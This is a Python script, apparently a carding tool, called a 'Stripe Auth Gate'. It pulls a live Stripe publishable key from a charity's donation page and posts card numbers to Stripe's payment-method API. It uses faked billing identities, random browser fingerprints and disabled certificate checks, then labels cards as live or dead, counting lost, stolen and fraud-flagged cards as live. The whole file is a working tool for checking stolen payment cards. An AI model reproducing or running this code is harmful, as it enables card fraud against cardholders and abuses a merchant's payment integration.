"""
Multi-Merchant Stripe Auth Gate
REAL AUTH - Uses Stripe's payment method creation with verification
This contacts Stripe's servers which verify with the bank
"""

import requests
import re
import random
from typing import Tuple, Optional
from faker import Faker
from user_agent import generate_user_agent
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Stripe PK keys from various merchants
STRIPE_PK_SOURCES = [
    ("https://ccfoundationorg.com/donate/", "CCFoundation"),
]


def _generate_stripe_ids() -> dict:
    def rand_hex(n):
        return ''.join(random.choice('0123456789abcdef') for _ in range(n))
    return {
        'guid': f"{rand_hex(8)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(12)}",
        'muid': f"{rand_hex(8)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(12)}",
        'sid': f"{rand_hex(8)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(12)}",
    }


def _extract_stripe_pk(session: requests.Session, ua: str, url: str) -> Optional[str]:
    """Extract Stripe PK key from merchant page"""
    headers = {
        'User-Agent': ua,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
    }
    
    try:
        response = session.get(url, headers=headers, timeout=20, verify=False)
        if response.status_code != 200:
            return None
        
        html = response.text
        
        patterns = [
            r'pk_live_[A-Za-z0-9]{20,}',
            r'"publishableKey":\s*"(pk_live_[^"]+)"',
            r"Stripe\(['\"]?(pk_live_[A-Za-z0-9]+)",
        ]
        
        for pattern in patterns:
            match = re.search(pattern, html)
            if match:
                pk = match.group(1) if '(' in pattern else match.group(0)
                if pk.startswith('pk_live_'):
                    return pk
        
        return None
    except:
        return None


def _verify_card_stripe(session: requests.Session, pk_key: str, ua: str,
                         card_num: str, card_mon: str, card_yer: str, card_cvc: str,
                         billing: dict) -> Tuple[str, bool]:
    """
    Verify card via Stripe payment method creation
    This contacts Stripe which verifies with the bank
    
    Returns (result_message, is_live)
    """
    url = "https://api.stripe.com/v1/payment_methods"
    
    full_year = f"20{card_yer}" if len(card_yer) == 2 else card_yer
    ids = _generate_stripe_ids()
    
    data = {
        'type': 'card',
        'card[number]': card_num,
        'card[cvc]': card_cvc,
        'card[exp_month]': card_mon,
        'card[exp_year]': full_year,
        'billing_details[name]': billing['name'],
        'billing_details[email]': billing['email'],
        'billing_details[address][city]': billing['city'],
        'billing_details[address][country]': billing['country'],
        'billing_details[address][line1]': billing['address'],
        'billing_details[address][postal_code]': billing['zip'],
        'billing_details[address][state]': billing['state'],
        'guid': ids['guid'],
        'muid': ids['muid'],
        'sid': ids['sid'],
        'payment_user_agent': 'stripe.js/c74c4f2f9d; stripe-js-v3/c74c4f2f9d',
        'time_on_page': str(random.randint(30000, 90000)),
        'key': pk_key,
    }
    
    headers = {
        'User-Agent': ua,
        'Accept': 'application/json',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Origin': 'https://js.stripe.com',
        'Referer': 'https://js.stripe.com/',
    }
    
    try:
        response = session.post(url, data=data, headers=headers, timeout=30, verify=False)
        result = response.json()
        
        if 'error' in result:
            error = result['error']
            code = error.get('code', '')
            message = error.get('message', '')
            decline_code = error.get('decline_code', '')
            
            # Bank response errors
            if code == 'incorrect_cvc' or 'cvc' in message.lower() or 'security code' in message.lower():
                return "CCN", True  # Card live but CVV wrong
            elif code == 'expired_card':
                return "DECLINED - Card Expired", True
            elif code == 'invalid_number' or 'invalid card number' in message.lower():
                return "DECLINED - Invalid Number", False
            elif code == 'card_declined':
                if decline_code == 'do_not_honor':
                    return "DECLINED - Do Not Honor", True
                elif decline_code == 'insufficient_funds':
                    return "DECLINED - Insufficient Funds", True
                elif decline_code in ('stolen_card', 'lost_card'):
                    return "DECLINED - Lost/Stolen Card", True
                elif decline_code == 'fraudulent':
                    return "DECLINED - Fraud", True
                elif decline_code == 'generic_decline':
                    return "DECLINED - Bank Declined", True
                elif decline_code:
                    return f"DECLINED - {decline_code}", True
                return "DECLINED - Card Declined", True
            elif 'rate limit' in message.lower():
                return "DECLINED - Rate Limited", False
            
            return f"DECLINED - {message[:35]}", False
        
        # Check for successful payment method
        if 'id' in result and result['id'].startswith('pm_'):
            card_info = result.get('card', {})
            brand = card_info.get('brand', 'unknown').upper()
            last4 = card_info.get('last4', '****')
            country = card_info.get('country', 'XX')
            
            # Check card checks
            checks = card_info.get('checks', {})
            cvc_check = checks.get('cvc_check', 'unknown')
            
            if cvc_check == 'pass':
                return f"AUTH ✅ [{brand} ****{last4}] {country} - CVV Pass", True
            elif cvc_check == 'fail':
                return "CCN", True
            else:
                return f"AUTH ✅ [{brand} ****{last4}] {country}", True
        
        return "DECLINED - No payment method", False
        
    except Exception as e:
        return f"DECLINED - {str(e)[:30]}", False


def check(card_num: str, card_mon: str, card_yer: str, card_cvc: str) -> str:
    """
    Auth check - verifies card with bank via Stripe
    Uses CC Foundation's Stripe integration for verification
    """
    if len(card_yer) == 4:
        card_yer = card_yer[2:]
    
    session = requests.Session()
    ua = generate_user_agent()
    fake = Faker()
    
    first_name = fake.first_name()
    last_name = fake.last_name()
    
    billing = {
        'name': f"{first_name} {last_name}",
        'email': f"{first_name.lower()}.{last_name.lower()}{random.randint(10, 99)}@gmail.com",
        'address': fake.street_address(),
        'city': fake.city(),
        'state': fake.state_abbr(),
        'zip': fake.zipcode(),
        'country': 'US',
    }
    
    # Try each PK source
    for url, name in STRIPE_PK_SOURCES:
        pk_key = _extract_stripe_pk(session, ua, url)
        
        if not pk_key:
            continue
        
        result, is_live = _verify_card_stripe(session, pk_key, ua,
                                               card_num, card_mon, card_yer, card_cvc,
                                               billing)
        
        if is_live or "AUTH" in result or "CCN" in result:
            return f"{result} [{name}/Stripe]"
        
        return result
    
    return "DECLINED - No accessible merchant"


if __name__ == "__main__":
    import sys
    if len(sys.argv) >= 5:
        result = check(sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4])
        print(result)
    else:
        print("Usage: python stripe_multi_auth.py <card_num> <month> <year> <cvv>")
